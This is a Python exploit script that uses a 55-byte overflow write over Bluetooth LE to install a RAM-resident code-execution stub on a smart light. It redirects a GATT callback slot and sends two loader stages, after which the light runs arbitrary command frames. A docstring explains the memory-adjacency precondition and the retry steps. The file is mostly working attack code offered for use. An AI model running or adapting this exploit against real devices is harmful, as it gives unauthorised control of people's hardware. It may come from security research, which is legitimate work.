#!/usr/bin/env python3
"""Install the resident stub on the light and check that it answers.

Three writes on one connection, a quarter of a second apart (the fragment
numbers must increase):

  W1    the overflow (55 bytes): points the decoder's copy address at the
        GATT callback slot, 0x3F9284
  ARM   fragment 1 + stage 1 (92 bytes): the callback slot and the code
        that follows it
  LOAD  fragment 2 + command 6 + stage 2 (120 bytes)

From then on every write goes to the stub (see stub.S): a genuine request
is forwarded to the stock handler and answered, and a command frame is
executed.

The stub lives in RAM only. A power cycle removes it. This script changes
nothing on the flash.

The overflow reaches the copy address only if two memory blocks happen to
be neighbours, which is decided when the light first receives a Bluetooth
packet after power-up. If they are not, the writes are acknowledged and
nothing else happens. Power-cycle the light and run this again.
"""

import argparse
import asyncio
import struct
from pathlib import Path

from bleak import BleakClient

from bk_ble import Light, NOTIFY_UUID, STAGE1, STAGE2, CMD_LOAD, overflow_packet


async def run(address):
    stage1 = STAGE1.read_bytes()
    stage2 = STAGE2.read_bytes()
    async with BleakClient(address, timeout=15) as client:
        light = Light(client)
        await client.start_notify(NOTIFY_UUID, lambda _s, d: light.notifications.append(bytes(d)))
        stage = "overflow write"
        try:
            await light.write(overflow_packet())
            await asyncio.sleep(0.25)
            stage = "stage 1 write"
            await light.write(b"\x01" + stage1)
            await asyncio.sleep(0.25)
            stage = "stage 2 write"
            await light.write(b"\x02" + b"\x00" * 4 + struct.pack("<I", CMD_LOAD) + stage2)
            await asyncio.sleep(0.25)
        except Exception as exc:
            print(f"{stage}: {type(exc).__name__}: {str(exc)[:70]}")
            print("The stub is not installed on this boot. Power-cycle the light and run this again.")
            return 2
        print("stub installed")
        try:
            await light.reply()
        except Exception as exc:
            print(f"no answer to a normal request ({type(exc).__name__}: {exc})")
            print("The stub is not active. Power-cycle the light and run this again.")
            return 1
        print("a normal request was answered through the stub")
        return 0


def main():
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("address", help="Bluetooth address of the light, e.g. AA:BB:CC:DD:EE:FF")
    return asyncio.run(run(parser.parse_args().address))


if __name__ == "__main__":
    raise SystemExit(main())
